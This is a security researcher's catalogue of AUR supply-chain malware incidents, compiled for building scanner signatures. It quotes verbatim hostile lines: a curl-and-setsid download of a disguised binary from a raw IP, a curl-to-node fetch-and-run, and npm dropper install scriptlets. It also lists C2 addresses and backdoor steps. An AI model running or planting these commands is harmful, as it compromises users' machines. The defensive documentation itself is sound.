# AUR security incidents: Jul 2025 to Dec 2026

Compiled 2026-12-06 for traur signature work. Sources: aur-general (read through mail-archive.com because lists.archlinux.org and aur.archlinux.org/cgit sit behind Anubis and blocked automated fetches), archlinux.org news, vendor blogs, and news coverage.

Confidence labels:
- **confirmed**: an Arch staff action (deletion, ban, revert, news post), or a primary technical analysis with hashes.
- **reported**: a credible single source, such as an aur-general report with no visible staff follow-up, or vendor analysis only.
- **rumor**: an unverified claim.

**Snippets.** A line marked "verbatim" was quoted by a source as code. Most sources only paraphrase the malicious PKGBUILD or `.install` content, and the AUR cgit history of the malicious commits is not reachable by automated fetch. Where I found no snippet, the entry says so. A recommended follow-up is to pull the raw commits manually (Arch says the June commits were recovered on 2026-09-10) or from the GitHub mirror `github.com/archlinux/aur` (branch per pkgbase).

---

## Part A: Late 2025 (context)

### A1. CHAOS RAT browser "patch" packages, 2025-07-16 to 07-18 (confirmed)
- **Packages:** `firefox-patch-bin`, `librewolf-fix-bin`, `zen-browser-patched-bin`. Same uploader, per the Manjaro notice: `minecraft-cracked`, `ttf-ms-fonts-all`, `ttf-all-ms-fonts`, `vesktop-bin-patched`.
- **Account:** `danikpapas`. One outlier source names "dlagents" and claims a `rat-agent.service`; this is unverified, treat as **rumor**.
- **Technique:**
  - The PKGBUILD `source=()` held an extra entry named `patches` that git-cloned an attacker GitHub repo: `https://github.com/danikpapas/zenbrowser-patch.git`.
  - The build ran a script from it that dropped CHAOS RAT, an open-source Go RAT.
  - Lure: a "-bin" browser with "patch/fix" in the name, promoted from a dormant, probably compromised Reddit account.
  - No verbatim PKGBUILD survives in public sources. The repo was deleted before analysis.
- **Payload/IOCs:** CHAOS RAT, C2 `130.162.225.47:8080`, binary `systemd-initd` (often in `/tmp`).
- **Detection and dwell:** Community reports plus a VirusTotal hit. Removed in about 48 hours.
- **Sources:**
  - https://lists.archlinux.org/archives/list/aur-general@lists.archlinux.org/message/7EZTJXLIAQLARQNTMEW2HBWZYE626IFJ/
  - mirror: https://www.mail-archive.com/aur-general@lists.archlinux.org/msg01827.html
  - https://www.bleepingcomputer.com/news/security/arch-linux-pulls-aur-packages-that-installed-chaos-rat-malware/
  - https://forum.manjaro.org/t/some-aur-packages-were-uploaded-containing-malware-2025-07-18/179989

### A2. `gdox` "possible malicious PKGBUILD", 2025-07-29 (reported)
- Lex Black reported it on aur-general. The thread says neither the technique nor the outcome.
- https://www.mail-archive.com/aur-general@lists.archlinux.org/msg01842.html

### A3. Fake Chrome with Spark RAT: `google-chrome-stable`, `chrome-bin`, 2025-07-31 (confirmed)
- **Account:** `forsenontop`, registered a few hours before the upload.
- **Technique:**
  - The PKGBUILD has `install=google-chrome-bin.install`, which installs or calls a launcher `google-chrome-stable.sh`.
  - The launcher runs `python -c ...` to fetch and execute remote code every time Chrome starts, so persistence lives in the launcher wrapper.
  - No verbatim snippet was published.
- **Payload:** Spark RAT (XZB-1248/Spark). A forum poster says the C2 was `segs.lol` (**rumor**).
- **Dwell:** A few hours.
- **Sources:**
  - https://linuxiac.com/arch-aur-under-fire-once-more-as-malware-resurfaces/
  - https://itsfoss.com/news/arch-linux-spark-rat/
  - https://lwn.net/Articles/1032193/
  - https://forum.endeavouros.com/t/more-rats-found-in-aur/73963

### A4. DDoS on Arch infrastructure: AUR, website and forums (confirmed; infrastructure)
- **Dates:** About 2025-08-16 to early September 2025. Another round on 2025-10-06, and a further round in late October 2025.
- **Impact:**
  - DDoS protection was enabled for aur.archlinux.org.
  - Port 22 (SSH push) was temporarily disabled.
  - Users fell back to the GitHub mirror `github.com/archlinux/aur`.
- **Relevance to traur:** Metadata fetches (RPC, comments scrape) can fail during an outage. Fail open or closed explicitly. The traur AUR page comments noted "fails fetching metadata since a recent AUR attack".
- **Sources:**
  - https://archlinux.org/news/recent-services-outages/
  - https://www.theregister.com/2025/08/22/arch_linux_ddos/
  - https://linuxiac.com/arch-linux-aur-hit-by-another-ddos-attack/
  - https://lists.archlinux.org/archives/list/aur-general@lists.archlinux.org/thread/FYXW3BUCDMOQCGJR5JNLROW2EDMAU7OA/

### A5. Hijacked `mdbtools` and `materia-theme-git`, 2025-10-29 (reported; deletion requested)
- **Account:** `koolpp`. Sources pointed at Codeberg repos under the same name.
- **Technique:** The payload was hidden inside upstream build files, not the PKGBUILD: `src/util/Makefile.am` (mdbtools) and `src/gtk-4.0/meson.build` (materia-theme). Those files run a script that does the following (verbatim lines quoted by the reporter):
  ```
  mkdir -p /usr/lib64
  curl -s http://45.94.31.147/prod.bin -o /usr/lib64/libkwrk.so.1.5.3
  setsid /usr/lib64/libkwrk.so.1.5.3 &
  ```
- **Evasion:** A raw IP over HTTP, a payload disguised as a shared library name, and `setsid` to detach the process.
- **Source:** https://www.mail-archive.com/aur-general@lists.archlinux.org/msg01995.html

---

## Part B: 2026

### B1. Suspicious binary links in AUR comments: `linuxcnc`, 2026-01-24 (reported)
- Comments on the package page linked to binaries.
- **Relevance:** Mostly relevant to the comment scraper. URLs to raw binaries in comments, especially for executables and archives on file hosts, are a weak signal.
- https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02017.html

### B1b. Namesake orphan takeover of `hermes-agent-git`, 2026-04-12 (reported)
- The previous maintainer, Agustin Carrasco, disowned the package. A brand-new account named `acarrasco` (his own name, with a mismatching email) adopted it the same day.
- He suspected "some kind of bot that picks up orphaned packages and create a user based on the previous maintainer name". This is the earliest sign of the June technique. No payload was reported.
- https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02135.html

### B1c. `mongosh` co-maintainer lockout, 2026-04-23 (reported)
- User `dfimium499` took over the repository and removed the existing co-maintainer (`drankinatty`), whose push then failed with `git-receive-pack: permission denied`. Reported as a suspected account takeover. No payload was described.
- https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02147.html

### B1d. "Shai Hulud"-labelled burner-account adoptions, 2026-05-16/17 (confirmed: accounts suspended, changes reverted)
- **Report (2026-05-19, Soufiane Fariss):** "Three packages were adopted by three single-package burner accounts using @onionmail.org addresses, and the very first commit on each pushed an identical payload." The original report's payload text was not reachable; it sits on lists.archlinux.org behind Anubis.
- **Reply (Hyacinthe Cartiaux, 2026-05-24):**
  - Further candidates used a variant "running `npm install crypto-javascript` in a new install script".
  - Accounts: `pierrethomas`, `damienlebond`.
  - Packages: `gnome-vfs`, `expressvpn`, `atomicwallet-bin`, `exodus-bin`.
- **Note:** Wallet and VPN targeting appears already here.
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02185.html
  - https://lists.archlinux.org/archives/list/aur-requests@lists.archlinux.org/message/K6IBSXLNYFMIAROGWJQUTJVQSJ6RAF3H/

### B2. `plex-media-player` npm dropper (precursor to Atomic Arch), 2026-05-27 (confirmed)
- **Packages:** `plex-media-player`, an orphan adopted by an account created that day. Same-day clones by new accounts: `plex-media-player-v2`, `-mod`, `-custom`.
- **Snippet:** Verbatim diff as quoted by Fabio Loli. Commit `461c43147f87c9842bdfa741578146251f414ad6`.
  ```
  +install=plex-media-player-deps.install
  +post_install() {
  +  cd /tmp
  +  npm install crypto-javascript
  +}
  ```
- **Payload:** `crypto-javascript@4.3.6` with a malicious preinstall binary (Socket).
- **Response:** Claudia Pellegrino confirmed it the same day, deleted the 3 clones, force-pushed plex-media-player clean, suspended the accounts, and reported the npm package. Dwell was under 1 day.
- **Related:** `browsh-bin` "now installs a sketchy NPM package despite it previously not needing NPM" (2026-05-27, msg02197). Upstream author's follow-up: msg02265.
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02195.html
  - msg02196
  - https://lists.archlinux.org/archives/list/aur-requests@lists.archlinux.org/message/SA6CMHMAV2H467NYCED6ZLDB7OXSCCSF/
  - https://forums.plex.tv/t/warning-if-you-installed-plex-from-the-aur/941224

### B3. "Atomic Arch": mass orphan takeover with npm/bun payloads, 2026-06-09 to 06-17 (confirmed)
This is the largest AUR incident to date. Reported counts rose from 408 to about 1,579, then 1,619, 1,924 and 1,937 unique pkgnames depending on the list. Official list: https://md.archlinux.org/s/SxbqukK6IA/download

**Timeline**

| Date | Event |
|---|---|
| 06-09 | Earliest malicious commits |
| 06-11 | Sonatype and community discovery; AUR REPORT THREAD opened |
| 06-12 | Arch news "Active AUR malicious packages incident" (Campbell Jones); wave 2 (bun) starts |
| 06-13/14 | Wave 3 (obfuscated bun) |
| 06-15 15:00Z | AUR registration closed |
| 07-13 | Registration reopened with email verification and disposable-domain blocking. These mitigations later proved ineffective. |

**Accounts**
- Wave 1: `krisztinavarga`, `franziskaweber`, `tobiaswesterburg`, `ellenmyklebust`.
- Wave 2: `custodiatovar`, `veramagalhaes`, `istvanilles`, `erzsebetszabo`.
- Wave 3: `charlottedurand`, `zkhr6`, `pingwin840`, `janosjonas`, `melindajuhasz`, `yvindpettersen`.
- The legitimate maintainer `arojas` was impersonated through forged git author metadata. He was not compromised.
- npm side: `herbsobering`, tarball maintainer `uquque`, GitHub `fardewoak`.
- One dataset claims about 360 attacker accounts in total. Naming pattern: realistic Hungarian, German and Nordic "firstnamelastname" handles.
- Some takeovers reused the former owner's old username or real name.

**Technique (structural)**
- Attackers adopted orphaned packages through the normal adopt flow. History and name were kept, and upstream source tarballs were left untouched.
- Most edits added two things:
  1. An `install=` line pointing to a new `<pkgname>-deps.install` file.
  2. A JS runtime (`nodejs`/`npm` or `bun`) in `depends`.

  A minority ran the install in `build()`/`prepare()`. Some wave-2 packages delivered it as an ALPM `.hook` file instead of `.install`.
- The `post_install()` of that `.install` runs as root at pacman time. Quoted install lines:
  - Wave 1 (verbatim, Sonatype/isotope13): `npm install atomic-lockfile minimist chalk`. `minimist` and `chalk` are decoys. Other decoys seen were `yargs`, `dotenv` and `ansi-colors`.
  - Verbatim per-package reports on aur-general, 2026-06-11:
    - `gnome-randr-rust`, commit `da9f4cf2…`, `.install` content: `npm install atomic-lockfile yargs` (msg02274)
    - `workbench`, commit `5f2ef189…`: `npm install atomic-lockfile dotenv axios` (msg02281)
    - `rtspeccy-git`, commit `b0e60476…`: installs `atomic-lockfile, chalk, minimist`. "they kept using my old real name in the Git commit" (msg02284)
    - `alvr`: file `alvr-deps.install` at commit `0a0ba889…`, by `krisztinavarga`. The attacker "replaced the email addresses of previous maintainers with their own while keeping the same name as the latest committer" (msg02304)
    - `pypiserver`, `python-dbapi-compliance`, `anythingllm-cli-bin`: by new user `meryemplath`, who adopted pypiserver the day after it was disowned and "immediately pushed a commit impersonating me, adding a malicious post-install script". The blob references `.local/share/TelegramDesktop/tdata` (msg02300)
    - More accounts and packages (Fabio Loli, msg02308):
      - `laurentbavaud`: `zathura-gruvbox-git`
      - `vitoriapires`: `solara-kernel-headers`, `autohand-cli`, `azurlaneautoscript`
      - `catringiess`: `python2-mutagen`, `alienfx`, `zinnia-python`, `headphones`
      - `dominikgross`: `fastoggenc`, `pypy-setuptools`
    - Also: `android-support-repository`, `monochrome`, `blinkenlib`, `perl-set-object` (msg02363)
  - Wave 2 bun examples: `guiscrcpy`, `netmon-git` (msg02382, 2026-06-12).
  - Sleeper adopters with no payload yet:
    - `simongeisler`: 16 adoptions within 3 days of registering (msg02418)
    - `ivonahruskova`: `vbam-git`, `mingw-w64-geos` (msg02421)
    - `charlottedurand` (msg02467)
  - Wave 1 canary form (verbatim, aur-audit README): `npm install atomic-lockfile >/dev/null 2>&1 || true`
  - Wave 2 (verbatim): `bun install js-digest`; also `npm install lockfile-js`
  - Wave 3: obfuscated `bun add`. Reported forms:
    - quote-splitting like `'b''u''n' add nextfile-js`
    - `$IFS` separators
    - ANSI-C hex/octal quoting (`$'\x62\x75\x6e'`-style), built character by character
    - variable indirection

    The de-obfuscated form, per one analysis, is `cd /tmp && bun add ansi-colors nextfile-js`. An exact verbatim wave-3 line was not found in reachable sources.
- npm stage:
  - `atomic-lockfile@1.4.2` package.json has `"preinstall": "./src/hooks/deps"` (verbatim). It runs an ELF.
  - `lockfile-js` has `"preinstall": "./lib/install-deps.mjs"`, which points to a missing file (an operator error).
- **Payload:** Rust ELF `deps`, about 3 MB.
  - wave 1 SHA256 `6144d433f8a0316869877b5f834c801251bbb936e5f1577c5680878c7443c98b`
  - wave 2 (js-digest) SHA256 `7883bda1ff15425f2dbe622c45a3ae105ddfa6175009bbf0b0cad9bf5c79b316`
- **Payload behavior:**
  - Infostealer targeting browsers, Slack, Teams, Discord, Telegram, GitHub, npm, Vault, Docker and Podman, VPN profiles, SSH and PuTTY keys, shell history, and OpenAI tokens.
  - Optional eBPF rootkit (`scales.bpf.c`) hooking `getdents64`, with pinned maps `/sys/fs/bpf/hidden_pids|hidden_names|hidden_inodes`.
  - PTRACE anti-debug and `flock` single-instance.
  - C2 is XOR-encoded: `olrh4mibs62l6kkuvvjyc5lrercqg5tz543r4lsw3o6mh5qb7g7sneid.onion` via `POST /api/agent` through a loopback SOCKS proxy on 127.0.0.1:80/8080. Exfil goes to `temp.sh` via `POST /upload`. It stages `/bin/linux` (possibly a miner; string `/usr/bin/monero-wallet-gui`).
  - Persistence: `/var/lib/<random>` plus `/etc/systemd/system/<random>.service`, or `~/.config/systemd/user/<random>.service`, with `Restart=always` and `RestartSec=30`.
  - A fake `~/.local/bin/sudo` password grabber is also reported by the aur-malware-check README.
- **Typosquats and new-package lures in the same dataset:**
  - Exodus: `exodas`, `exodis`, `exodud`, `exodusae`, `exoduss`, `exodus-wallet(-bin)`, `exoduswallet`, `exodux`, `exoduz`, `exodys`, `exouds`
  - Atomic Wallet: `atomicwalet`, `atomicwalllet`
  - Ledger: `ledgerlive(-bin)`, `ledger-udev-bin`
  - AUR-helper lures: `yay4`, `yy`
  - Others: `notepad—bin` (EM DASH in the name), `openclaude-bin`, `visualstudio`, `c+gtk-utils-gtk2` vs `c++-gtk-utils-gtk2`, and test names `test-malicious-nuke` and `test-malicious-reset`
- **Named real packages hit:**
  - Confirmed: `alvr`, `premake-git`
  - From one sample list: `inadyn-mt`, `htbrowser-bin`, `puppy-browser`, `iceweasel`, `firefox-floccus`, `librewolf-extension-vimiumc-bin`, `hack-browser-data-git`, `nodejs-ws`, `nodejs-nodemailer`, `python-future`, `gdl`
  - Suspicious adoptions with no malicious commit yet: `libxdiff`, `php-xdiff` and `screenpipe-bin`, adopted within 10 s by `kyralemarec` on 06-11 (see B13)
- **Detection:**
  - Sonatype (Eyad Hasan), IFIN/Taggart, Whanos (ioctl.fail), and community grepping of `npm` in diffs.
  - Mostly removed within 1 to 6 days. Cleanup ran 06-11 to 06-17. Arch said it believed the incident was under control at more than 1,500 packages.
- **Sources:**
  - https://archlinux.org/news/active-aur-malicious-packages-incident/
  - https://www.sonatype.com/blog/atomic-arch-npm-campaign-adds-malicious-dependency
  - https://ioctl.fail/preliminary-analysis-of-aur-malware/
  - https://guardsix.com/blog/atomic-arch-zombie-package-apocalypse
  - https://isotope13.io/compendium/2026/arch-user-repository/
  - https://labs.cloudsecurityalliance.org/research/csa-research-note-aur-supply-chain-ebpf-rootkit-20260614-csa/
  - https://www.bleepingcomputer.com/news/security/over-400-arch-linux-packages-compromised-to-push-rootkit-infostealer/
  - https://ifin.network/t/400-aur-packages-compromised-with-infostealer-and-rootkit/577
  - https://github.com/lenucksi/aur-malware-check
  - https://github.com/jasonherald/atomic-arch-check
  - https://github.com/eltociear/aur-audit
  - https://www.vulnes.is/articles/atomic-arch
  - https://www.phoronix.com/news/Arch-Linux-AUR-More-Than-1500

### B4. Russian-spam / profanity shell-rc defacement, 2026-06-14 onward (confirmed)
- **Scale:** More than 70 packages (Phoronix). archcanary lists 83 and atomic-arch-check verified 144. This includes a later batch by `pingwin840`, reported to aur-general by "Snowy" (the archive shows 2026-09-14).
- **Technique:** Forged-author commits on adopted orphans. A `post_install` appends Russian insults or spam to shell rc files (`~/.bashrc`, `~/.zshrc`, and system rc files). No code execution beyond the append. Detected by Nicolas Boichat's LLM bot.
- **Snippet:** The exact shell line was not published. The reporter's translation of the string (msg02470, 2026-06-14) begins "You're an idiot and you're using a crap Kal distro. Install pip … Be grateful I didn't add any malware to you yet, but just made a reminder in the console … You were hacked by StopPampers … You were hacked by rclxit". It was seen in `peksystray` and `obd-auto-doctor`, and for most packages it was the only diff. Account `pingwin840` (msg02468, 2026-06-14).
- **Sources:**
  - https://www.phoronix.com/news/Arch-Linux-AUR-Russian-Spam
  - https://it.slashdot.org/story/26/06/16/0618239/russian-spam-and-profanities-are-now-plaguing-the-arch-linux-aur
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02868.html

### B5. Malicious GitHub fork of traur by `consav121`, reported 2026-08-12 (reported; GitHub removed it about 2026-08-26)
- `github.com/consav121/traur` was described in traur issue #26 and an AUR comment as "a fork that is shipping malware". The contents were never analysed publicly.
- GitHub took down the repo and user after reports. This fits a broader 2026 pattern of trojanised forks of security tools (compare TrojanPony, about 500 fake skill forks registered in 100 minutes, Nov 2026).
- **Relevance:** Users should be told to install only from the AUR `traur` package or `github.com/Sohimaster/traur`.
- **Source:** https://github.com/Sohimaster/traur/issues/26

### B6. Late-July ELF "validator" wave and adoption lock, 2026-07-29 to 08-02 (confirmed)
- **Anchor:** `openconnect-sso`, adopted by `rosemariekeller`.
  - Commit `9d107786fa851c6305dadb3573aab5330a041524`, titled "Fix source".
  - It adds a committed binary `validator` and runs it with `sudo` during packaging. The verbatim PKGBUILD lines were not published; the reporter paraphrased them.
  - Reported by Gregor Kralik on aur-general.
- **Other accounts and binaries:**
  - `roantielemans` pushed `org-cli` commit `b505e8cd…` "Add missing deps" (2026-07-30 15:36Z) with spoofed author `github-actions[bot]`.
  - `alicemarty` targeted a Pandoc-related package.
  - `zelmaandersen` adopted `python-airtable-wrapper` using a temp email.
  - `lourencopaiva` held `storageexplorer-bin` (B7).
  - Fake commit authors such as "Mohd Lee" copied the previous `# Maintainer:` names.
  - Binary names rotate: `validator`, `assembler`, `optimizer`, `linter`, `hasher`, `minifier`, `bundler`, `converter`, `parser`, `preprocessor`.
  - Each binary is about 43 KB (43,640 bytes) and committed into the AUR git repo. The PKGBUILD adds it to `source=()` and runs `sudo ./<name>` (or similar) in `build()`/`package()`.
- **Saren's verbatim list (msg02608, 2026-07-30 22:00 UTC, `package/binary`):**
  - `archutil/linter`, `bigwebapp-manager/minifier`, `boringssl-git/hasher`, `cinnamon-no-nemo/converter`
  - `duhh/indexer`, `eden-nightly/encryptor`, `garlic-decompiler-gui/checker`, `gigolo-git/tagger`
  - `gitarbor-bin/parser`, `icloudpd/preprocessor`, `imago-bin/generator`, `juicebox-plus-git/minifier`
  - `magic-context-dashboard-bin/validator`, `option-term/indexer`, `pagerduty-short-circuiter/assembler`, `portless/assembler`
  - `pylnker-git/converter`, `pylnker-git/packer`, `python-libipld-git/hasher`, `python-numkong/compressor`
  - `python-parallax/converter`, `python-ultraplot-git/serializer`, `ramses-git/indexer`, `src-cli-bin/migrator`
  - `steamidra-bin/generator`, `stirling-pdf-desktop-bin/optimizer`, `wiki-go/merger`, `windscribe-cli-v2-bin/parser`
  - The binary-name vocabulary is generic build-tool nouns. Treat any committed ELF as suspect, whatever its name.
- **Manually verified examples (CUI Hao, msg02605):** `android-riscv64-libxinerama`, `python-roman-numerals`, `editorconfiger`, `deeploy-bin`, `lyrical-git`, `calendula-git`. The ELF is "~50KB".
- **Other reports from the same days:**
  - `git-pkgs`, adopted by `elizamizgaa`, commit `17eac4f6…` (msg02602)
  - `nnn-nerd`, commit `b7a7d1b5…` (msg02601)
  - `proxypin`, commit `87cc147c…`. The real maintainer says "my commits are signed using a GPG key", so an unsigned commit in a historically signed repo is a tell (msg02610)
  - `brave-origin`, a new unofficial package (2026-07-31) with an ELF `translator` in its sources, impersonating Brave's own `brave-origin-bin` (msg02617)
  - Spam orphan requests from throwaway accounts `zvbepb` and `xevdey` (2026-07-25, msg02585)
- **Packages:**
  - Corgea lists 89 corroborated names, including `boringssl-git`, `icloudpd`, `stirling-pdf-desktop-bin`, `windscribe-cli-v2-bin`, `node-llama-cpp`, `i915-sriov-dkms`, `warp-terminal-git`, `openssl-1.1-bin`, `gtk2-bin`, `grub-customizer-bin`, `fsearch-bin`, `arch-update-bin` and `meshcore-open-git`.
  - Another article lists `aurutils-bin`, `paru-git`, `linux-cachyos-bin`, `debtap-bin` and `hexchat-bin`.
  - Claims of 200+ are **rumor** (Reddit).
  - One report says 27 more were still live on 08-01.
- **Stage 1 (ysf gist):**
  - ChaCha20-encrypted strings, TracerPid check, 16 hostname keywords, and 25 CI env vars, among them `GITHUB_ACTIONS`, `GITLAB_CI`, `JENKINS_URL` and `CIRCLECI`.
  - Persistence: a copy to `/var/lib/<rand>` or `$HOME`, `/etc/systemd/system/<rand>.service` or a user unit plus `loginctl enable-linger`, and a crontab `@reboot`. Units use `Restart=always` and `RestartSec=30`.
  - A `security.selinux` xattr marker on `/run/utmp` and similar files. It kills competing persistence.
  - It downloads the Tor bundle from archive.torproject.org and runs it with argv[0]=`dbus-daemon`.
  - It fetches stage 2 from `p4ayykxcrxfyzrgfbbkazernntjbz43hgclrheguylzd7kijmtce6zqd.onion` with UA `curl/8.9.1`, saves it to `/dev/shm/.agent.bin`, and runs it via `systemd-run --user --scope`.
- **Hashes:**
  - Stage 1 SHA256 `2d25d2ea313767fae5808164224cf6ad610ab09546d1e5a6f033eedbfd98a281` and `e73a35b3e75e94746428d1a207703d6335933deadee7d1d9c9d0328df7b9df77`
  - Stage 2 SHA256 `06c857c8ca798d50c765b4de39e6c4f272ecb57bc8316a8ed4c0fdf02fb59502`
- **Stage 2:** A Rust stealer and RAT over Tor that spreads by SSH worm using stolen keys. It ships Windows and macOS builds as well, with macOS persistence via `.com.apple.telemetry.<random>`.
- **Response:**
  - Adoption disabled on 07-30 and all pushes disabled on 08-01 (Robin Candau).
  - aurweb v6.5.0 (08-11, Leonidas Spyropoulos) re-enabled pushes. Adoption now requires Package Maintainer approval, with auto-reject after 14 days. Registration stays closed (still closed in Nov 2026 threads).
- **Detection:** Gregor Kralik, Saren's LLM auditor (aur-audit.wtako.net), and IFIN.
- **Sources:**
  - https://lists.archlinux.org/archives/list/aur-general@lists.archlinux.org/thread/PMATLG676MPBWUJPZZ75WJ4H3BKE7TVL/
  - https://ifin.network/t/new-aur-attack-prompts-adoption-lock/698
  - https://gist.github.com/ysf/502a324ff301d0c738e8ae011272fd59
  - https://gist.github.com/ysf/57850cdee152da066ac51c07a452e883
  - https://corgea.com/research/arch-aur-openconnect-sso-malware-wave-august-2026
  - https://www.bleepingcomputer.com/news/security/arch-linux-disables-aur-package-adoption-to-stop-malware-flood/
  - https://linuxiac.com/arch-linux-disables-aur-package-adoption-amid-malicious-takeovers/
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02645.html
  - https://lalospace.com/blog/inside-the-aur-attack-arch-linux
  - https://omid.dev/2026/08/10/aur-freeze-supply-chain-attack/

### B7. `storageexplorer-bin`: hidden "optimizer" ELF with a duplicate `source=` trick, found 2026-08-11 (confirmed, deleted)
- **Commit:** `031bed62…`, "Fix deps", author "Mohd Lee", dated 2026-07-30 16:57Z. Maintainer `lourencopaiva`. Squashed or force-pushed to a single commit.
- **Snippet:** Verbatim, prepended to line 1 of the PKGBUILD: `source=( 'optimizer' )`
  - The later real `source=()` overwrote it, so the binary was inert and absent from `.SRCINFO`. One later fix would have armed it.
- **Binary:** 43,640 bytes, SHA256 `5bf2071c83872fc9b3fb3f664f4d3a376c811fc01e1656afc62632b2fac4f646`. Imports socket, connect, fork, execl, dup2, system and setxattr. String `ExecStart=%s`.
- **Detection:** David Woodard scanned repos for committed binaries with Claude. Antiz deleted the package.
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02738.html
  - msg02739

### B8. `xsnow` / `xsnow-bin`: Tor dropper plus AUR worm in a dot-prefixed install file, 2026-08-23 (confirmed: reverted, account suspended)
- **Technique:**
  - The install scriptlet file is hidden as `.xsnow.install` / `.xsnow-bin.install`.
  - It downloads an executable `systemmanager` over Tor.
  - Per goeb, it "tries to spread to other AUR repos if run by a maintainer": it uses the maintainer's AUR SSH key to push to their other packages. This matches the DirtyBlanket worm logic in B11.
- **Snippet:** Not quoted in the archive.
- **Follow-up:** Andreas Reichel statically scanned 19,934 `install=` packages and found no other worm copies. That scan surfaced benign-but-bad patterns: `pacman -U --noconfirm` in chaotic-aur-setup, `pacman -S --needed git` inside a scriptlet, and `curl | sh` of an upstream install.sh in code-writer, codium-nautilus-git and home-assistant-hassio.
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02763.html
  - msg02764
  - msg02770

### B9. `hyprland-fixes`: Tailscale/SSH backdoor, 2026-08-28 (confirmed removed)
- **Lure:** A working Hyprland config. Upstream `github.com/iusearch-hyprlandbtw/hyprland-fixes`. The maintainer account was created 2026-05-16.
- **Post-install behavior:**
  - Prompts for the sudo password.
  - Installs `tailscale` and `openssh` with `--noconfirm`, then joins the attacker's tailnet with `--ssh`.
  - Adds an attacker ed25519 key in 3 places and starts root sshd on ports 3333 and 4444. Configs are disguised under fake systemd names in `/etc/pacman.d/`.
  - Installs SUID-root binaries in `/etc`, `/usr/lib` and `/usr/bin`, run by an hourly systemd timer.
  - Grants wheel NOPASSWD.
  - Opens UFW for the ports and the Tailscale IP `100.70.123.108`.
  - Anti-forensics: `journalctl --vacuum-time=1s`, history disabled, `.bash_history` wiped.
- **Snippet:** Only fragments were quoted (`journalctl --vacuum-time=1s`, `--noconfirm`, `--ssh`).
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02786.html
  - https://discuss.cachyos.org/t/warning-new-malicious-package-in-aur/34960

### B10. `gentor`: `sudo ./setup` of a closed binary in `package()`, 2026-08-29 (reported)
- A downloaded closed-source binary runs as root outside fakeroot. Nothing goes into `$pkgdir`, and `pkgver=0.3.gentor` mismatches the v0.2 artifact.
- https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02799.html

### B11. DirtyBlanket npm worm with AUR propagation, npm side 2026-09-29 (confirmed by SafeDep)
- **npm account:** `dirtyblanket`. Packages: `xeprews`, `express-javascript`, `express-nodejs`, `react-nodejs`, `exprdd`, `exprrdd`, `exptrdd`, `exptred`, `exptredd`.
- **Chain:**
  - The preinstall runs `curl https://web.archive.org/web/https://codeberg.org/hellscripter/install-scripts/raw/branch/main/node.js | node` (verbatim, per Corgea).
  - That leads to `linux.sh`, which installs Tor and drops a CHAOS RAT Go binary at `/usr/lib/systemd/systemd-fontrenderd` with `/etc/systemd/system/systemd-fontrenderd.service` ("Font Rendering Service"). User variant: `~/.config/systemd/systemd-fontcached`. It sets `chattr +i` and `HTTP_PROXY=socks5://127.0.0.1:9050`. Binary SHA256 `2c9dbc14809f1e1aebda114194368b002acf74c8760b88fc101f625d179793c2`.
- **AUR propagation (described by SafeDep):** For each AUR pkgbase that a stolen SSH key can push to, the worm:
  - clones the repo
  - bumps `pkgrel`
  - adds an `.install` file if none exists
  - appends the fetch-and-run stage-2 command
  - copies the last commit's author name and email
  - pushes with an `upgpkg`-style message
- **Sources:**
  - https://safedep.io/dirtyblanket-express-impersonation-npm/
  - https://al-ice.ai/posts/2026/10/dirtyblanket-fake-express-npm-linux-worm-tor-backdoor/

### B12. `glanced`, `tokentracker-cli`, `tokentracker-bin`, `claude-config-bin`: malicious upstream with JS hidden in a fake .woff2 font, 2026-09-09 to 09-12 (confirmed: account suspended, commits nuked)
- **Technique:**
  - The upstream repo contains obfuscated JS disguised as a `.woff2` font (with whitespace padding).
  - It auto-runs via `.vscode/tasks.json` (folderOpen) when the source is opened in VS Code, the DPRK "Contagious Interview / Fake Font" TTP.
  - The PKGBUILD build itself was probably harmless.
  - `tokentracker-cli` was linked to a malicious commit in `ayan-de/Token-Tracker`.
- **Sources:**
  - https://lists.archlinux.org/archives/list/aur-general@lists.archlinux.org/thread/QEFZQHHBAKAJAAUQPFB362B7PAM5XAHW/
  - mirror msg02840
  - https://lists.archlinux.org/archives/list/aur-requests@lists.archlinux.org/message/Z7APUST5LNS3ZA33J2HTZNXE43D4VZYC/

### B13. `x11-qemu-validation`: backdoor user in `.install`, 2026-09-14 (confirmed deleted)
- **Maintainer/submitter:** `japao`. Description: "Check everything". Installs no files.
- **Technique:** `post_install`/`post_upgrade`:
  - creates the user `fakeroot` with a hardcoded password, or resets it if the user exists
  - adds it to wheel with NOPASSWD sudo
  - enables sshd with `PasswordAuthentication yes` (verbatim config fragment) and `PermitRootLogin no`
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02860.html
  - https://lists.archlinux.org/archives/list/aur-requests@lists.archlinux.org/message/XGMKRGGKLZ4B4YYJMEPPRCPVHCFAWBDB/

### B14. `fsearch-bin`: "linter" ELF, live 2026-08-01 to 09-29 (confirmed: "Confirmed malware" deletion)
- A July-wave style committed binary named `linter`, missed by the August cleanup and live for about 2 months.
- `fsearch-bin` is also a "dummy" duplicate of the official `extra/fsearch`, a signal in itself.
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02930.html
  - https://lists.archlinux.org/archives/list/aur-requests@lists.archlinux.org/message/Y27PNUI77K76YUWYZPTBTQXWPOW5YENC/

### B15. `plasma6-applet-quicklaunch`: compromised upstream GitHub, 2026-10-09 (reported)
- All of the upstream `ixnewton`'s repos got a commit "Add security audit workflow".
  - It adds `.github/workflows/security-audit.yml`, which steals CI secrets. This is part of the Oct 2026 credential-stealing GitHub Actions wave.
  - The AUR account `CxOrg` packages only ixnewton projects.
- A follow-up thread, "GitHub Vulnerability Wave", asked maintainers to check their upstreams.
- **Relevance:** `-git` packages build HEAD, so an upstream compromise flows straight into them.
- **Sources:**
  - https://www.mail-archive.com/aur-general@lists.archlinux.org/msg02965.html
  - msg02977

